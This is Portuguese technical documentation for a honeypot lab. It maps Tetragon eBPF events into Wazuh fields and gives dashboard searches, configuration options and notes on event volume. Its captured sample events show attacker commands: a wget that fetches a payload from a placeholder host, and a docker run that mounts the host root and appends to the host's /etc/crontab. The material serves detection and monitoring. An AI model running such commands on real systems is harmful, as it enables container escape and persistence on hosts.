# Campos dos eventos do Tetragon no Wazuh

Como um evento sai do Tetragon, chega ao Wazuh e vira campos que dá para filtrar no painel.

## O caminho do evento

1. O Tetragon (VM 101) grava cada evento como **uma linha JSON** em `/var/log/tetragon/tetragon.log`.
2. O agente do Wazuh lê esse arquivo e põe na frente o cabeçalho `<data> EBPF tetragon-events:` (`out_format` do `ossec.conf` da VM 101).
3. No manager (VM 102), o decoder `tetragon` reconhece o cabeçalho e o decoder JSON separa os campos.
4. As regras (`docs/REGRAS.md`) usam esses campos. A 110000 (nível 3) transforma **todo** evento em alerta, com a linha inteira em `full_log`.
5. No painel, cada campo aparece com o prefixo `data.` (ex.: `data.process_exec.process.binary`).

## Tipos de evento

| Tipo | Quando aparece | Precisa de política? |
|---|---|---|
| `process_exec` | todo programa executado | não |
| `process_exit` | todo programa que termina | não |
| `process_kprobe` | uma função do kernel vigiada por uma política (`kprobes:`) | sim |
| `process_lsm` | um hook LSM vigiado por uma política (`lsmhooks:`) | sim |
| `process_tracepoint` | um tracepoint vigiado por uma política | sim |

## Exemplo real: `process_exec`

Um `wget` executado dentro de um contêiner do atacante (L3), capturado no lab validado (13/11/2026). As listas `cap` foram encurtadas com `"..."` e alguns namespaces e credenciais foram tirados para caber; o evento real tem todos.

```json
{
  "process_exec": {
    "process": {
      "exec_id": "RUJQRjo1OTY1MDkxOTUwMTc4ODoxMzkwOA==",
      "pid": 13908,
      "uid": 165536,
      "cwd": "/",
      "binary": "/usr/bin/wget",
      "arguments": "-T2 -q http://192.0.2.1/x",
      "flags": "execve rootcwd clone inInitTree",
      "start_time": "2026-11-13T02:50:05.661070430Z",
      "auid": 4294967295,
      "docker": "54eb77da305596e2b01855e936ba4d7",
      "parent_exec_id": "RUJQRjo1OTY1MDkxNjM4OTkyMDoxMzc4OQ==",
      "cap": { "permitted": ["CAP_CHOWN", "DAC_OVERRIDE", "..."], "effective": ["CAP_CHOWN", "DAC_OVERRIDE", "..."] },
      "ns": { "user": { "inum": 4026532397 }, "pid": { "inum": 4026532464 }, "net": { "inum": 4026532465 }, "mnt": { "inum": 4026532461 } },
      "process_credentials": { "uid": 165536, "euid": 165536 },
      "tid": 13908,
      "in_init_tree": true
    },
    "parent": {
      "pid": 13789,
      "binary": "/bin/sh",
      "arguments": "-c \"wget -T2 -q http://192.0.2.1/x; docker ps -q | wc -l; docker run --rm -v /:/hostroot alpine sh -c \"echo \\\"# hp-cadeia\\\" >> /hostroot/etc/crontab\"\"",
      "docker": "54eb77da305596e2b01855e936ba4d7",
      "...": "os mesmos campos do process"
    }
  },
  "node_name": "EBPF",
  "time": "2026-11-13T02:50:05.661069305Z"
}
```

## Exemplo real: `process_kprobe`

Um `sh` dentro de um contêiner com a raiz do host montada, escrevendo no `/etc/crontab` do host. Política `escape-mount` (hoje em `kit/exemplos-politicas/`), capturado em 12/11/2026. `cap`, `ns` e credenciais tirados para caber.

```json
{
  "process_kprobe": {
    "process": {
      "pid": 8799,
      "uid": 165536,
      "binary": "/bin/sh",
      "arguments": "-c \"echo \"# hp-teste\" >> /hostroot/etc/crontab\"",
      "docker": "1a3f56213d89e4ba2339b617510a1a5",
      "...": "os mesmos campos do process_exec"
    },
    "parent": {
      "pid": 8768,
      "binary": "/usr/bin/containerd-shim-runc-v2",
      "arguments": "-namespace moby -id 1a3f5621… -address /run/containerd/containerd.sock"
    },
    "function_name": "security_file_permission",
    "args": [
      { "file_arg": { "path": "/hostroot/etc/crontab", "permission": "-rw-r--r--" } },
      { "int_arg": 2 }
    ],
    "action": "KPROBE_ACTION_POST",
    "policy_name": "escape-mount",
    "return_action": "KPROBE_ACTION_POST"
  },
  "node_name": "EBPF",
  "time": "2026-11-12T21:48:24.278981061Z"
}
```

## Os campos que mais importam

| Campo (no painel, com `data.` na frente) | O que é | Exemplo |
|---|---|---|
| `process_exec.process.binary` | o programa executado (caminho real) | `/usr/bin/wget` |
| `process_exec.process.arguments` | os argumentos, numa linha só | `-T2 -q http://192.0.2.1/x` |
| `process_exec.process.uid` | o usuário, **visto da VM 101** | `165536` (root da isca), `166536` (`admin` da isca), `0` (root da VM 101) |
| `process_exec.process.ns.user.inum` | o namespace de usuário: diz a camada | `4026531837` = L1; outro número = L2/L3 |
| `process_exec.process.docker` | id do contêiner (só em L3) | `54eb77da…` |
| `process_exec.process.pid`, `exec_id` | identificam o processo | |
| `process_exec.parent.binary`, `.arguments` | o processo pai | `/bin/sh -c "…"` |
| `process_exec.process.cwd` | a pasta onde rodou | `/` |
| `process_kprobe.policy_name` | a política que gerou o evento | `escape-mount` |
| `process_kprobe.function_name` | a função do kernel vigiada | `security_file_permission` |
| `process_kprobe.action` | o que a política fez | `KPROBE_ACTION_POST` (avisou), `…_SIGKILL` (matou), `…_OVERRIDE` (negou) |
| `process_lsm.policy_name` | o mesmo, para hooks LSM | `escape-mount-contencao` |
| `time` | quando o kernel viu o evento (UTC) | `2026-11-13T02:50:05.66Z` |
| `full_log` (sem `data.`) | a linha inteira, como saiu do Tetragon | |

Em `process_exit`, os mesmos campos ficam em `process_exit.process.*`, mais `process_exit.status` (código de saída) e `process_exit.signal` (ex.: `SIGKILL`).

## O limite: listas de objetos

O Wazuh transforma objetos (`{…}`) em campos e listas de textos (ex.: `cap.permitted`) em texto separado por vírgula. **Listas de objetos não viram campos:**

- `process_kprobe.args[]` (os argumentos da função vigiada: o arquivo, a porta, o endereço);
- `process_exec.ancestors[]` e `process_kprobe.ancestors[]` (a cadeia de processos acima do pai; ligada no lab com `enable-ancestors: base,kprobe`).

Eles ficam **só no `full_log`**. Consequências:
- uma regra não consegue casar com um campo `args` ou `ancestors`; ela usa o `policy_name`, o `process` e o `parent` (por isso as políticas do lab já filtram o arquivo ou a porta no kernel);
- no painel, para achar algo dentro dessas listas, busque no texto do `full_log` (abaixo).

**[a confirmar na execução]** o formato exato dos `ancestors` no `full_log` (os exemplos acima são anteriores a essa opção).

## Filtrar no painel

No painel do Wazuh, **Threat Hunting → Events** (ou **Discover**, com o índice `wazuh-alerts-*`), escreva a busca na barra de cima (linguagem DQL) e ajuste o período no canto direito. **[a confirmar]** os nomes dos menus no painel 4.14.

| Para ver | Busca |
|---|---|
| todos os eventos do Tetragon | `rule.groups:tetragon` |
| só o que rodou na isca e nos contêineres (L2/L3) | `rule.id:110005` (ou `rule.groups:tetragon and not data.process_exec.process.ns.user.inum:4026531837`) |
| só L3 (contêineres do atacante) | `rule.groups:tetragon and data.process_exec.process.docker:*` |
| um programa | `data.process_exec.process.binary:"/usr/bin/wget"` |
| os eventos de uma política | `data.process_kprobe.policy_name:"corte-sessao"` |
| o que um usuário da isca fez | `data.process_exec.process.uid:166536` (admin) ou `:165536` (root) |
| um texto dentro do evento inteiro (inclusive `args` e `ancestors`) | `full_log:"c2.evil"` **[a confirmar]** se o campo aceita busca por frase |
| alertas graves | `rule.level >= 12` |

Clique em **Add** ao lado de um campo, na lista da esquerda, para vê-lo como coluna.

## Acrescentar ou tirar campos

As opções do Tetragon ficam em `/etc/tetragon/tetragon.conf.d/` na VM 101: **um arquivo por opção**, com o nome da opção (sem `--`) e o valor dentro. Vêm de `kit/vm101/tetragon/conf.d/`. Para mudar:

```bash
# [101] (root) ex.: tirar os ancestrais dos eventos de kprobe
echo base > /etc/tetragon/tetragon.conf.d/enable-ancestors
docker restart tetragon
```

Reiniciar o **Tetragon** é seguro (não é o `docker`). As políticas do `tetragon.tp.d` voltam sozinhas; as carregadas ao vivo (contenção da escalada e corte) **somem** e precisam ser recarregadas.

**Ligadas no lab:**

| Arquivo em `conf.d` | Valor | Efeito |
|---|---|---|
| `enable-ancestors` | `base,kprobe` | a lista `ancestors` nos eventos de execução e de kprobe (o respondedor do corte usa) |
| `enable-process-cred` | `true` | o bloco `process_credentials` (uid, euid, gid…) |
| `enable-process-ns` | `true` | o bloco `ns` (namespaces): é o que separa L1 de L2/L3 |
| `export-denylist` | 2 linhas JSON | **não** exporta processos do próprio agente do Wazuh (`/var/ossec/…`) nem os filhos dele |
| `export-filename`, `export-file-max-size-mb`, `export-file-max-backups` | arquivo, 50 MB, 10 | onde grava e quanto guarda (até ~550 MB) |

**Por que o filtro de `/var/ossec/` fica:** o agente roda comandos sozinho a cada poucos minutos (`df -P`, `netstat`, `last`, inventário do sistema) e as Active Responses. Sem o filtro, cada um vira evento, que o próprio agente lê e envia: ruído constante e um laço do agente observando a si mesmo. Os processos que **o atacante** roda nunca começam em `/var/ossec/`.

**O filtro de `PROCESS_EXIT` saiu** nesta versão: o fim de cada processo também chega ao Wazuh (com o código de saída e o sinal que o matou). Isso mostra, por exemplo, o `wget` morto pelo corte (`signal: SIGKILL`). Custo: cerca de **o dobro** de eventos.

**Outras opções que acrescentam ou filtram campos** (não ativadas). Confira a lista exata com o comando da Fase 4 do guia (`tetragon --help`). **[a confirmar na v1.7.0]**:

| Opção | O que faz |
|---|---|
| `--enable-ancestors` | outros tipos além de `base,kprobe` (ex.: `tracepoint`, `uprobe`, `lsm`) |
| `--enable-process-environment-variables` | as variáveis de ambiente do processo (pode expor senhas) |
| `--enable-cgidmap`, `--enable-pod-info`, `--enable-k8s-api` | informações de pod e cgroup do Kubernetes (não se aplicam aqui) |
| `--expose-stack-addresses`, `--expose-kernel-addresses` | endereços da pilha nas políticas com `kernelStackTrace` |
| `--field-filters` | **escolhe campos**: `{"event_set":["PROCESS_EXEC"],"fields":"process.binary,process.arguments,process.uid","action":"INCLUDE"}` deixa só esses campos |
| `--redaction-filters` | apaga trechos dos argumentos por expressão regular (ex.: senhas na linha de comando) |
| `--export-allowlist`, `--export-denylist` | escolhem **quais eventos** saem (o lab usa a denylist) |

Para ativar uma: crie o arquivo com o nome da opção em `conf.d` (ex.: `field-filters`, com o JSON dentro) e `docker restart tetragon`.

## Custo em volume e memória

Com a 110000 no nível 3 e o `PROCESS_EXIT` exportado, **todo** processo de **todas** as camadas vira dois alertas (início e fim), com a linha inteira (2 a 4 KB) no `full_log`.

- **Em repouso:** a VM 101 roda processos o tempo todo (timers do sistema, os seguidores da isca, o próprio `hp-verifica-l1`). **[a confirmar na execução]** quantos por hora.
- **Num ataque:** um `docker run` ou um `apt-get` dentro da isca gera centenas a milhares de eventos em segundos.
- **Disco da VM 102:** o índice `wazuh-alerts-*` cresce com cada alerta (o evento decodificado mais o `full_log`, ~2 vezes o tamanho da linha).
- **Memória da VM 102:** o *indexer* tem memória fixa (metade da RAM da VM). Uma rajada grande deixa o painel lento e as buscas demoram.
- **VM 101:** o Tetragon guarda um cache dos processos (mais memória com `enable-ancestors`); o arquivo de eventos fica limitado a ~550 MB.

**Medir** (VM 102):

```bash
# [102] alertas da 110000 desde o inicio do arquivo de hoje, e tamanho dos indices
sudo grep -c '"id":"110000"' /var/ossec/logs/alerts/alerts.json
C=/etc/wazuh-indexer/certs; sudo curl -s --cacert $C/root-ca.pem --cert $C/admin.pem --key $C/admin-key.pem "https://127.0.0.1:9200/_cat/indices/wazuh-alerts-*?v&h=index,docs.count,store.size"
```

**Se pesar demais:** volte a 110000 para o nível 1 (só os eventos com regra específica viram alerta) ou use o `--field-filters` para cortar campos.
